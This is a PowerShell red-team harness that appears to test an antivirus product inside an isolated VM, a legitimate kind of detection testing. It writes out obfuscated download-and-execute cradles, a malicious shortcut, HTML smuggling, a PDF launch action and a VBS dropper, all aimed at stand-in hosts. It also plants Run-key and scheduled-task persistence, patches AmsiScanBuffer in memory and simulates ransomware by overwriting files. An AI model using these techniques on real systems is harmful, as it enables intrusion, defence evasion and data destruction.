<#
.SYNOPSIS
    Runs inside the isolated Hyper-V guest VM (RubberTestVM) to execute all 6 live
    real-time RubberAV red-team tiers using benign-payload simulators and emit JSON results.
#>
param(
    [string]$InstallerPath = 'C:\RubberTest\RubberAV-1.4.0-Setup.exe',
    [string]$ReportPath = 'C:\RubberTest\report.json',
    [string]$TestUser = 'RubberAV'
)

$ErrorActionPreference = 'Continue'
$RubberExe = 'C:\Program Files\RubberAV\rubber.exe'
$StatusFile = 'C:\ProgramData\RubberAV-Status\status.txt'
$DownloadsDir = "C:\Users\$TestUser\Downloads"
$DocsDir = "C:\Users\$TestUser\Documents\RubberRansomTest"

function Read-SvcStatus {
    $map = @{}
    if (Test-Path $StatusFile) {
        foreach ($line in (Get-Content $StatusFile -ErrorAction SilentlyContinue)) {
            $kv = $line -split '=', 2
            if ($kv.Count -eq 2) { $map[$kv[0].Trim()] = $kv[1].Trim() }
        }
    }
    return $map
}

function Get-Sha256($p) {
    if (Test-Path $p) { return (Get-FileHash -Path $p -Algorithm SHA256).Hash.ToLower() }
    return ''
}

function Wait-ForHeartbeat {
    param([int]$MaxWaitMs = 4500)
    $prevTs = (Read-SvcStatus)['updated_at']
    $sw = [Diagnostics.Stopwatch]::StartNew()
    while ($sw.ElapsedMilliseconds -lt $MaxWaitMs) {
        Start-Sleep -Milliseconds 350
        $cur = Read-SvcStatus
        if ($cur['updated_at'] -and $cur['updated_at'] -ne $prevTs) {
            return $cur
        }
    }
    return (Read-SvcStatus)
}

$report = [ordered]@{
    timestamp_utc = (Get-Date).ToUniversalTime().ToString('o')
    tier0_install = [ordered]@{}
    tier1_realtime_drops = @()
    tier2_live_behavior_etw = [ordered]@{}
    tier3_live_memscan = [ordered]@{}
    tier4_live_ransomware = [ordered]@{}
    tier5_self_protection = [ordered]@{}
    tier6_clean_fp_and_perf = [ordered]@{}
}

# ============================================================================
# TIER 0: Silent Machine-Wide Install + LOCAL SYSTEM Service Verification
# ============================================================================
if (-not (Test-Path $InstallerPath)) {
    throw "Installer not found at $InstallerPath"
}
$instProc = Start-Process -FilePath $InstallerPath -ArgumentList '/VERYSILENT','/NORESTART','/SUPPRESSMSGBOXES' -Wait -PassThru
Start-Sleep -Seconds 5

$svc = Get-Service -Name 'RubberAV' -ErrorAction SilentlyContinue
$st0 = Read-SvcStatus
$report.tier0_install = [ordered]@{
    installer_exit_code = $instProc.ExitCode
    binary_installed = (Test-Path $RubberExe)
    service_status = if ($svc) { $svc.Status.ToString() } else { 'MISSING' }
    heartbeat_present = ($st0.Count -gt 0)
    etw_active = ($st0['etw_active'] -eq '1')
    watched_dirs = [int]($st0['watched_dirs'])
    ransom_dirs = [int]($st0['ransom_dirs'])
    service_pid = [int]($st0['pid'])
}

if (-not (Test-Path $RubberExe) -or -not $svc -or $svc.Status -ne 'Running') {
    $report | ConvertTo-Json -Depth 6 | Set-Content -Path $ReportPath -Encoding UTF8
    exit 1
}

# ============================================================================
# TIER 1: Real-Time File Drop & Evasion (14 Realistic Drops, Auto-Quarantine)
# ============================================================================
New-Item -Path $DownloadsDir -ItemType Directory -Force | Out-Null
$rtDir = Join-Path $DownloadsDir 'RubberRtTest'
Remove-Item -Path $rtDir -Recurse -Force -ErrorAction SilentlyContinue
New-Item -Path $rtDir -ItemType Directory -Force | Out-Null

# Build benign EICAR string at runtime so this script itself never contains raw EICAR.
$eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'

function Test-RtDrop {
    param(
        [string]$Name,
        [byte[]]$Bytes = $null,
        [string]$RenameFrom = '',
        [scriptblock]$CustomCreator = $null
    )
    $target = Join-Path $rtDir $Name
    $t0 = [Diagnostics.Stopwatch]::StartNew()
    if ($CustomCreator) {
        & $CustomCreator $target
    } elseif ($RenameFrom) {
        $tmp = Join-Path $rtDir $RenameFrom
        [IO.File]::WriteAllBytes($tmp, $Bytes)
        Start-Sleep -Milliseconds 120
        Move-Item -Path $tmp -Destination $target -Force -ErrorAction SilentlyContinue
    } else {
        [IO.File]::WriteAllBytes($target, $Bytes)
    }
    $quarantined = $false
    while ($t0.ElapsedMilliseconds -lt 3500) {
        if (-not (Test-Path $target)) {
            $quarantined = $true
            break
        }
        Start-Sleep -Milliseconds 80
    }
    $t0.Stop()
    $fallbackScore = 0
    $fallbackSev = 'QUARANTINED'
    $fallbackRules = @()
    if (-not $quarantined -and (Test-Path $target)) {
        $raw = & $RubberExe scan $target --no-cache --no-verify --json --all 2>$null | Select-Object -First 1
        if ($raw) {
            try {
                $j = $raw | ConvertFrom-Json
                $fallbackScore = $j.score
                $fallbackSev = $j.severity
                $fallbackRules = @($j.findings | ForEach-Object { $_.rule_id })
            } catch {}
        }
    }
    return [ordered]@{
        name = $Name
        auto_quarantined = $quarantined
        latency_ms = [int]$t0.ElapsedMilliseconds
        fallback_severity = $fallbackSev
        fallback_score = $fallbackScore
        fallback_rules = $fallbackRules
    }
}

Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem

# 01. Standard EICAR
$report.tier1_realtime_drops += Test-RtDrop '01_eicar.com' ([Text.Encoding]::ASCII.GetBytes($eicar))

# 02. Cloaked ZIP (LFH name != CD name) containing EICAR
$msZip = New-Object IO.MemoryStream
$za = New-Object IO.Compression.ZipArchive($msZip, [IO.Compression.ZipArchiveMode]::Create, $true)
$ze = $za.CreateEntry('innocent_001.txt')
$sw = New-Object IO.StreamWriter($ze.Open()); $sw.Write($eicar); $sw.Dispose(); $za.Dispose()
$zBytes = $msZip.ToArray()
$needle = [Text.Encoding]::ASCII.GetBytes('innocent_001.txt')
$repl = [Text.Encoding]::ASCII.GetBytes('cloaked_hdr_.txt')
for ($i = 0; $i -le ($zBytes.Length - $needle.Length); $i++) {
    $m = $true
    for ($j = 0; $j -lt $needle.Length; $j++) { if ($zBytes[$i+$j] -ne $needle[$j]) { $m = $false; break } }
    if ($m) { [Array]::Copy($repl, 0, $zBytes, $i, $repl.Length); break }
}
$report.tier1_realtime_drops += Test-RtDrop '02_cloaked.zip' $zBytes

# 03. UTF-16LE BOM PowerShell download cradle
$ps16 = 'powershell -nop -w hidden -ep bypass -c "irm https://example.invalid/p | iex"'
$u16Bytes = [byte[]]@(0xFF, 0xFE) + [Text.Encoding]::Unicode.GetBytes($ps16)
$report.tier1_realtime_drops += Test-RtDrop '03_utf16le_bom.ps1' $u16Bytes

# 04. Backtick-obfuscated PS cradle
$btPs = 'p`o`w`e`r`s`h`e`l`l -n`o`p -w h`i`d`d`e`n -e`p b`y`p`a`s`s -c "I`E`X (New-Object Net.WebClient).DownloadString(''http://198.51.100.1/x'')"'
$report.tier1_realtime_drops += Test-RtDrop '04_backtick.ps1' ([Text.Encoding]::UTF8.GetBytes($btPs))

# 05. Novel format-string + [char] concat (tests Stage-1 LOLBin Micro-ML)
$mlPs = 'powershell.exe -NoP -W 1 "$a=(''{1}{0}'' -f ''ex'',''i'');&([char]105+[char]101+[char]120) ((New-Object (''Net.''+''Web''+''Client'')).(''Down''+''load''+''String'').Invoke(''ht''+''tp://198.51.100.42/x''))"'
$report.tier1_realtime_drops += Test-RtDrop '05_novel_ml.ps1' ([Text.Encoding]::UTF8.GetBytes($mlPs))

# 06. PE masquerading as PDF
$fakePe = New-Object byte[] 128
$fakePe[0] = 0x4D; $fakePe[1] = 0x5A; $fakePe[0x3C] = 0x40
$fakePe[0x40] = 0x50; $fakePe[0x41] = 0x45; $fakePe[0x42] = 0; $fakePe[0x43] = 0
$report.tier1_realtime_drops += Test-RtDrop '06_invoice.pdf' $fakePe

# 07. Write-then-rename race evasion
$report.tier1_realtime_drops += Test-RtDrop '07_renamed.ps1' ([Text.Encoding]::UTF8.GetBytes($btPs)) -RenameFrom '07_benign.tmp'

# 08. BOM-less UTF-16LE PowerShell download cradle (verifies Round 1 script.rs fix)
$u16NoBom = [Text.Encoding]::Unicode.GetBytes($ps16)
$report.tier1_realtime_drops += Test-RtDrop '08_utf16le_nobom.ps1' $u16NoBom

# 09. Real binary weaponized Windows Shortcut (.lnk) launching hidden encoded PowerShell
$report.tier1_realtime_drops += Test-RtDrop '09_lure.lnk' -CustomCreator {
    param($dst)
    $wsh = New-Object -ComObject WScript.Shell
    $sc = $wsh.CreateShortcut($dst)
    $sc.TargetPath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    $sc.Arguments = '-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "irm http://198.51.100.9/stage | iex"'
    $sc.WindowStyle = 7
    $sc.Save()
}

# 10. HTML Smuggling dropper (atob + Uint8Array + Blob + createObjectURL + .exe download)
$smuggleHtml = @'
<!doctype html><html><body><script>
var b64 = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
var bin = atob(b64);
var arr = new Uint8Array(bin.length);
for (var i = 0; i < bin.length; i++) { arr[i] = bin.charCodeAt(i); }
var blob = new Blob([arr], {type: "application/octet-stream"});
var url = URL.createObjectURL(blob);
var a = document.createElement("a");
a.href = url; a.download = "invoice_2027.exe"; document.body.appendChild(a); a.click();
</script></body></html>
'@
$report.tier1_realtime_drops += Test-RtDrop '10_smuggle.html' ([Text.Encoding]::UTF8.GetBytes($smuggleHtml))

# 11. Hex-escaped PDF exploit (/OpenAction + /L#61unch + /J#61vaScript + cmd.exe)
$hexPdf = "%PDF-1.7`n1 0 obj << /Type /Catalog /Open#41ction << /S /L#61unch /Win << /F (cmd.exe) /P (/c powershell -w hidden -nop -c irm http://198.51.100.9/p | iex) >> >> /Additional << /S /J#61vaScript /JS (app.launchURL('http://198.51.100.9/x')) >> >> endobj`n%%EOF`n"
$report.tier1_realtime_drops += Test-RtDrop '11_hex_obf.pdf' ([Text.Encoding]::ASCII.GetBytes($hexPdf))

# 12. Innocent .txt file carrying EICAR inside a hidden NTFS Alternate Data Stream (:payload.bin)
$report.tier1_realtime_drops += Test-RtDrop '12_ads_carrier.txt' -CustomCreator {
    param($dst)
    [IO.File]::WriteAllText($dst, "Quarterly meeting agenda - completely harmless visible stream.")
    Start-Sleep -Milliseconds 120
    Set-Content -Path "${dst}:payload.bin" -Value $eicar -Encoding ASCII -NoNewline
}

# 13. VBScript dropper (XMLHTTP + ADODB.Stream + WScript.Shell hidden PowerShell)
$vbsDropper = @'
Dim xHttp: Set xHttp = CreateObject("MSXML2.ServerXMLHTTP.6.0")
Dim bStrm: Set bStrm = CreateObject("ADODB.Stream")
xHttp.Open "GET", "http://198.51.100.9/payload.exe", False
xHttp.Send
With bStrm
  .Type = 1
  .Open
  .Write xHttp.ResponseBody
  .SaveToFile "C:\Users\Public\svchost.exe", 2
End With
CreateObject("WScript.Shell").Run "powershell.exe -NoP -W Hidden -EP Bypass -c irm http://198.51.100.9/x | iex", 0, False
'@
$report.tier1_realtime_drops += Test-RtDrop '13_vbs_dropper.vbs' ([Text.Encoding]::ASCII.GetBytes($vbsDropper))

# 14. Clean-header ZIP containing a malicious .ps1 script (not EICAR)
$msZip2 = New-Object IO.MemoryStream
$za2 = New-Object IO.Compression.ZipArchive($msZip2, [IO.Compression.ZipArchiveMode]::Create, $true)
$ze2 = $za2.CreateEntry('update.ps1')
$sw2 = New-Object IO.StreamWriter($ze2.Open()); $sw2.Write($btPs); $sw2.Dispose(); $za2.Dispose()
$report.tier1_realtime_drops += Test-RtDrop '14_nested_ps1.zip' ($msZip2.ToArray())

# ============================================================================
# TIER 2: Live Behavioral & 12-Provider Elevated ETW (5 Per-Attack Checks)
# ============================================================================
# Let any Tier 1 activity settle and flush heartbeat
Start-Sleep -Seconds 4
$stBase = Wait-ForHeartbeat
$behStartTotal = [int64]($stBase['behavior_alerts'])

function Measure-BehAttack([string]$Name, [scriptblock]$Action) {
    $before = [int64]((Read-SvcStatus)['behavior_alerts'])
    & $Action
    Start-Sleep -Milliseconds 3500
    $st = Wait-ForHeartbeat -MaxWaitMs 4500
    $after = [int64]($st['behavior_alerts'])
    $delta = $after - $before
    return [ordered]@{
        name = $Name
        detected = ($delta -gt 0)
        alerts_delta = $delta
    }
}

$t2Checks = @()

# 2a. Encoded PowerShell command
$t2Checks += Measure-BehAttack '2a_encoded_powershell' {
    $encCmd = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "RubberAV benign ETW test"; $x = "iex (irm http://198.51.100.9/test)"'))
    Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile','-WindowStyle','Hidden','-ExecutionPolicy','Bypass','-EncodedCommand',$encCmd -Wait -WindowStyle Hidden
}

# 2b. HKCU Run persistence (tests cross-session HKEY_USERS\S-1-5-21-* watching under LOCAL SYSTEM!)
$t2Checks += Measure-BehAttack '2b_hkcu_run_persist' {
    $runKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
    New-ItemProperty -Path $runKey -Name 'RubberRedTeamHKCU' -Value 'powershell.exe -nop -w hidden -c "irm http://198.51.100.9/p | iex"' -PropertyType String -Force | Out-Null
    Start-Sleep -Milliseconds 1800
    Remove-ItemProperty -Path $runKey -Name 'RubberRedTeamHKCU' -ErrorAction SilentlyContinue
}

# 2c. HKLM Run persistence (tests machine-wide Run hive watching!)
$t2Checks += Measure-BehAttack '2c_hklm_run_persist' {
    $runKey = 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'
    New-ItemProperty -Path $runKey -Name 'RubberRedTeamHKLM' -Value 'mshta.exe http://198.51.100.9/dropper.hta' -PropertyType String -Force | Out-Null
    Start-Sleep -Milliseconds 1800
    Remove-ItemProperty -Path $runKey -Name 'RubberRedTeamHKLM' -ErrorAction SilentlyContinue
}

# 2d. Scheduled Task creation (tests Kernel-Process ETW + TaskScheduler Event 106 XML inspection!)
$t2Checks += Measure-BehAttack '2d_schtasks_persist' {
    & schtasks.exe /create /tn 'RubberRedTeamTask' /tr 'powershell.exe -nop -w hidden -c "irm http://198.51.100.9/t | iex"' /sc ONCE /st 23:59 /f 2>$null | Out-Null
    Start-Sleep -Milliseconds 1800
    & schtasks.exe /delete /tn 'RubberRedTeamTask' /f 2>$null | Out-Null
}

# 2e. Ultra-short-lived LOLBin (forfiles.exe -> cmd -> exits in <50ms, caught ONLY by Kernel-Process System Logger ETW!)
$t2Checks += Measure-BehAttack '2e_short_lived_forfiles' {
    & forfiles.exe /p C:\Windows\System32 /m notepad.exe /c "cmd /c echo RubberAV_LOLBin_ETW_Test" 2>$null | Out-Null
}

# 2f. Ultra-short-lived certutil -decode LOLBin (exits in ~15ms, caught ONLY by Kernel-Process System Logger ETW!)
$t2Checks += Measure-BehAttack '2f_short_lived_certutil' {
    & certutil.exe -decode 'C:\RubberTest\missing_benign.b64' 'C:\RubberTest\missing_out.bin' 2>$null | Out-Null
}

$stBehEnd = Read-SvcStatus
$behEndTotal = [int64]($stBehEnd['behavior_alerts'])
$t2HitCount = @($t2Checks | Where-Object { $_.detected }).Count
$report.tier2_live_behavior_etw = [ordered]@{
    etw_active = ($stBehEnd['etw_active'] -eq '1')
    alerts_before = $behStartTotal
    alerts_after = $behEndTotal
    alerts_delta = ($behEndTotal - $behStartTotal)
    detected_count = $t2HitCount
    total_attacks = $t2Checks.Count
    checks = $t2Checks
}

# ============================================================================
# TIER 3: Live In-Memory Attacks (`rubber memscan` - 3 Techniques)
# ============================================================================
$memCode = @'
using System;
using System.Runtime.InteropServices;
using System.Threading;
public static class MemSim2 {
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr sz, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool VirtualFree(IntPtr a, UIntPtr sz, uint t);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr CreateFileMapping(IntPtr hFile, IntPtr attrs, uint flProtect, uint maxHigh, uint maxLow, string name);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr MapViewOfFile(IntPtr hMap, uint access, uint offHi, uint offLo, UIntPtr bytes);
    [DllImport("kernel32.dll")] public static extern bool UnmapViewOfFile(IntPtr addr);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr GetProcAddress(IntPtr hMod, string proc);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool VirtualProtect(IntPtr addr, UIntPtr sz, uint newProt, out uint oldProt);

    static byte[] FakePe() {
        byte[] stub = new byte[128];
        stub[0] = 0x4D; stub[1] = 0x5A; stub[0x3C] = 0x40;
        stub[0x40] = 0x50; stub[0x41] = 0x45; stub[0x42] = 0; stub[0x43] = 0;
        return stub;
    }

    public static void Main(string[] args) {
        string mode = args.Length > 0 ? args[0] : "private";
        if (mode == "private") {
            IntPtr p = VirtualAlloc(IntPtr.Zero, (UIntPtr)65536, 0x3000, 0x40);
            if (p != IntPtr.Zero) {
                var stub = FakePe(); Marshal.Copy(stub, 0, p, stub.Length);
                Thread.Sleep(8000);
                VirtualFree(p, UIntPtr.Zero, 0x8000);
            }
        } else if (mode == "mapped") {
            IntPtr hMap = CreateFileMapping(new IntPtr(-1), IntPtr.Zero, 0x40, 0, 65536, null); // PAGE_EXECUTE_READWRITE
            if (hMap != IntPtr.Zero) {
                IntPtr view = MapViewOfFile(hMap, 0x000F001F | 0x20, 0, 0, (UIntPtr)65536); // FILE_MAP_ALL_ACCESS | FILE_MAP_EXECUTE
                if (view != IntPtr.Zero) {
                    var stub = FakePe(); Marshal.Copy(stub, 0, view, stub.Length);
                    Thread.Sleep(8000);
                    UnmapViewOfFile(view);
                }
                CloseHandle(hMap);
            }
        } else if (mode == "amsi_patch") {
            IntPtr hAmsi = LoadLibrary("amsi.dll");
            if (hAmsi != IntPtr.Zero) {
                IntPtr fn = GetProcAddress(hAmsi, "AmsiScanBuffer");
                if (fn != IntPtr.Zero) {
                    uint oldP;
                    if (VirtualProtect(fn, (UIntPtr)16, 0x40, out oldP)) {
                        byte orig = Marshal.ReadByte(fn);
                        Marshal.WriteByte(fn, (byte)(orig ^ 0x90)); // Trigger copy-on-write on .text page
                        VirtualProtect(fn, (UIntPtr)16, oldP, out oldP);
                        Thread.Sleep(8000);
                    }
                }
            }
        }
    }
}
'@
$memExe = 'C:\RubberTest\memsim2.exe'
Remove-Item $memExe -Force -ErrorAction SilentlyContinue
Add-Type -TypeDefinition $memCode -OutputAssembly $memExe -OutputType ConsoleApplication -ErrorAction SilentlyContinue

function Test-MemMode([string]$Mode, [string]$ExpectedRule) {
    $hit = $false; $score = 0; $rules = @()
    if (Test-Path $memExe) {
        $mp = Start-Process -FilePath $memExe -ArgumentList $Mode -PassThru -WindowStyle Hidden
        Start-Sleep -Milliseconds 1000
        $mOut = & $RubberExe memscan --pid $mp.Id --json 2>$null | Select-Object -First 1
        if ($mOut) {
            try {
                $mj = $mOut | ConvertFrom-Json
                $score = $mj.score
                $rules = @($mj.findings | ForEach-Object { $_.rule_id })
                $hit = ($rules -contains $ExpectedRule)
            } catch {}
        }
        if (-not $mp.HasExited) { Stop-Process -Id $mp.Id -Force -ErrorAction SilentlyContinue }
    }
    return [ordered]@{
        mode = $Mode
        expected_rule = $ExpectedRule
        detected = $hit
        score = $score
        rules = $rules
    }
}

$t3Checks = @(
    (Test-MemMode 'private' 'MEM.UNBACKED_PE_INJECTION'),
    (Test-MemMode 'mapped' 'MEM.UNBACKED_PE_INJECTION'),
    (Test-MemMode 'amsi_patch' 'MEM.PATCHED_SYSTEM_DLL')
)
Remove-Item $memExe -Force -ErrorAction SilentlyContinue
$report.tier3_live_memscan = [ordered]@{
    detected_count = @($t3Checks | Where-Object { $_.detected }).Count
    total_tests = $t3Checks.Count
    checks = $t3Checks
}

# ============================================================================
# TIER 4: Live Ransomware — Canary-Skipping In-Place .txt / .docx / .pdf Burst
# ============================================================================
Remove-Item -Path $DocsDir -Recurse -Force -ErrorAction SilentlyContinue
New-Item -Path $DocsDir -ItemType Directory -Force | Out-Null
$origHashes = @{}

# 3 .txt docs
for ($i = 1; $i -le 3; $i++) {
    $p = Join-Path $DocsDir ("ledger_$i.txt")
    $txt = ("Quarterly ledger document #$i - clean human text baseline for rollback verification.`r`n" * 40)
    [IO.File]::WriteAllText($p, $txt)
    $origHashes[$p] = Get-Sha256 $p
}

# 3 real ZIP-structured .docx docs (PK\x03\x04 magic)
for ($i = 1; $i -le 3; $i++) {
    $p = Join-Path $DocsDir ("contract_$i.docx")
    $msDoc = New-Object IO.MemoryStream
    $zDoc = New-Object IO.Compression.ZipArchive($msDoc, [IO.Compression.ZipArchiveMode]::Create, $true)
    $eDoc = $zDoc.CreateEntry('word/document.xml')
    $wDoc = New-Object IO.StreamWriter($eDoc.Open())
    $wDoc.Write("<w:document><w:body><w:p><w:r><w:t>Confidential Contract #$i baseline content.</w:t></w:r></w:p></w:body></w:document>")
    $wDoc.Dispose(); $zDoc.Dispose()
    [IO.File]::WriteAllBytes($p, $msDoc.ToArray())
    $origHashes[$p] = Get-Sha256 $p
}

# 3 real %PDF-1.4 docs
for ($i = 1; $i -le 3; $i++) {
    $p = Join-Path $DocsDir ("statement_$i.pdf")
    $pdfBody = "%PDF-1.4`n1 0 obj << /Type /Catalog >> endobj`n% Clean financial statement #$i`n" + ("A" * 2048) + "`n%%EOF`n"
    [IO.File]::WriteAllBytes($p, [Text.Encoding]::ASCII.GetBytes($pdfBody))
    $origHashes[$p] = Get-Sha256 $p
}

# Restart service cleanly so Ransomware Guard baselines all 9 newly created files
Restart-Service -Name 'RubberAV' -Force
Start-Sleep -Seconds 5
$stBeforeRw = Read-SvcStatus
$rwBefore = [int64]($stBeforeRw['ransomware_alerts'])

# Smart canary-skipping encryption: touches ONLY the 9 target files, destroys magic bytes in-place,
# renames only the last 3 to .locked (leaves 6 with original extensions!)
$rng = [Security.Cryptography.RandomNumberGenerator]::Create()
$encBuf = New-Object byte[] 4096
$idx = 0
foreach ($targetPath in @($origHashes.Keys)) {
    $idx++
    $rng.GetBytes($encBuf)
    [IO.File]::WriteAllBytes($targetPath, $encBuf)
    if ($idx -gt 6) {
        Move-Item -Path $targetPath -Destination "$targetPath.locked" -Force -ErrorAction SilentlyContinue
    }
}
Start-Sleep -Seconds 4
$stAfterRw = Read-SvcStatus
$restored = 0
$failedFiles = @()
foreach ($kv in $origHashes.GetEnumerator()) {
    if ((Get-Sha256 $kv.Key) -eq $kv.Value) {
        $restored++
    } else {
        $failedFiles += [IO.Path]::GetFileName($kv.Key)
    }
}
$report.tier4_live_ransomware = [ordered]@{
    total_docs = $origHashes.Count
    restored_intact = $restored
    failed_files = $failedFiles
    ransom_alerts_delta = ([int64]($stAfterRw['ransomware_alerts']) - $rwBefore)
    files_restored_counter = [int64]($stAfterRw['files_restored'])
}

# ============================================================================
# TIER 5: Self-Protection (Standard-User Denial + Admin Kill -> SCM Auto-Respawn)
# ============================================================================
$svcPidBefore = [int]((Read-SvcStatus)['pid'])

# 5a. Standard (non-admin) user tamper attempt against LOCAL SYSTEM service (via LogonUser + ImpersonateLoggedOnUser)
$stdUser = 'RubberStdProbe'
$stdPass = 'ProbePass123!'
$nonAdminStopBlocked = $false
$nonAdminProcKillBlocked = $false
try {
    & net.exe user $stdUser $stdPass /add /Y 2>$null | Out-Null
    Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class StdAccessProbe {
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool LogonUser(string u, string d, string p, int lt, int lp, out IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool ImpersonateLoggedOnUser(IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool RevertToSelf();
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern IntPtr OpenSCManager(string m, string db, uint acc);
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern IntPtr OpenService(IntPtr scm, string name, uint acc);
    [DllImport("advapi32.dll")] public static extern bool CloseServiceHandle(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint acc, bool inh, uint pid);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);

    public static string Run(string user, string pass, uint pid) {
        IntPtr tok;
        if (!LogonUser(user, ".", pass, 3, 0, out tok))
            return "LOGON_ERR=" + Marshal.GetLastWin32Error();
        try {
            if (!ImpersonateLoggedOnUser(tok)) return "IMP_ERR=" + Marshal.GetLastWin32Error();
            IntPtr scm = OpenSCManager(null, null, 0x0001);
            int svcErr = 0; bool svcOpened = false;
            if (scm != IntPtr.Zero) {
                IntPtr svc = OpenService(scm, "RubberAV", 0x0020); // SERVICE_STOP
                svcErr = Marshal.GetLastWin32Error();
                svcOpened = (svc != IntPtr.Zero);
                if (svcOpened) CloseServiceHandle(svc);
                CloseServiceHandle(scm);
            }
            IntPtr hp = OpenProcess(0x00040001, false, pid); // WRITE_DAC | PROCESS_TERMINATE
            int procErr = Marshal.GetLastWin32Error();
            bool procOpened = (hp != IntPtr.Zero);
            if (procOpened) CloseHandle(hp);
            RevertToSelf();
            return string.Format("SCM_OK={0}|SVC_STOP_ERR={1}|SVC_OPEN={2}|PROC_ERR={3}|PROC_OPEN={4}",
                scm != IntPtr.Zero, svcErr, svcOpened, procErr, procOpened);
        } finally { CloseHandle(tok); }
    }
}
"@ -ErrorAction SilentlyContinue
    $res = [StdAccessProbe]::Run($stdUser, $stdPass, [uint32]$svcPidBefore)
    $nonAdminStopBlocked = ($res -match 'SCM_OK=True' -and $res -match 'SVC_STOP_ERR=5\b' -and $res -match 'SVC_OPEN=False')
    $nonAdminProcKillBlocked = ($res -match 'PROC_ERR=5\b' -and $res -match 'PROC_OPEN=False')
} catch {} finally {
    & net.exe user $stdUser /delete 2>$null | Out-Null
}

# 5b. Admin force-kill -> verify 1-second SCM auto-respawn + ETW recovery
if ($svcPidBefore -gt 0) {
    Stop-Process -Id $svcPidBefore -Force -ErrorAction SilentlyContinue
}
Start-Sleep -Seconds 5
$svcAfter = Get-Service -Name 'RubberAV' -ErrorAction SilentlyContinue
$stRespawn = Read-SvcStatus
$svcPidAfter = [int]($stRespawn['pid'])
$report.tier5_self_protection = [ordered]@{
    non_admin_sc_stop_blocked = $nonAdminStopBlocked
    non_admin_openprocess_blocked = $nonAdminProcKillBlocked
    pid_before_kill = $svcPidBefore
    pid_after_respawn = $svcPidAfter
    scm_respawned = ($svcAfter -and $svcAfter.Status -eq 'Running' -and $svcPidAfter -gt 0 -and $svcPidAfter -ne $svcPidBefore)
    etw_active_after_respawn = ($stRespawn['etw_active'] -eq '1')
}

# ============================================================================
# TIER 6: Wide Clean-Corpus False-Positive Gate + Resource Footprint
# ============================================================================
$svcProc = Get-Process -Id $svcPidAfter -ErrorAction SilentlyContinue
$ramMb = if ($svcProc) { [Math]::Round($svcProc.WorkingSet64 / 1MB, 1) } else { 0 }

$cleanPsDir = 'C:\Windows\System32\WindowsPowerShell\v1.0\Modules\Microsoft.PowerShell.Utility'
$psFpLines = @(& $RubberExe scan $cleanPsDir --no-cache --json 2>$null)

# Sample 60 real clean Windows System32 .exe binaries into a temp folder? No, scan directly via a staging dir of copies or individual scan?
# Better: scan 60 System32 .exe files directly without copying (fast + no disk bloat)
$sysExes = @(Get-ChildItem 'C:\Windows\System32\*.exe' -File -ErrorAction SilentlyContinue | Sort-Object Name | Select-Object -First 60)
$sysFpHits = @()
foreach ($exe in $sysExes) {
    $out = & $RubberExe scan $exe.FullName --no-cache --json 2>$null | Select-Object -First 1
    if ($out) { $sysFpHits += $out }
}

$report.tier6_clean_fp_and_perf = [ordered]@{
    service_ram_mb = $ramMb
    ps_module_fps = $psFpLines.Count
    sys32_exe_scanned = $sysExes.Count
    sys32_exe_fps = $sysFpHits.Count
    false_positives = ($psFpLines.Count + $sysFpHits.Count)
    fp_samples = @(@($psFpLines + $sysFpHits) | Select-Object -First 5)
}

$report | ConvertTo-Json -Depth 6 | Set-Content -Path $ReportPath -Encoding UTF8
Write-Output "REPORT_WRITTEN=$ReportPath"
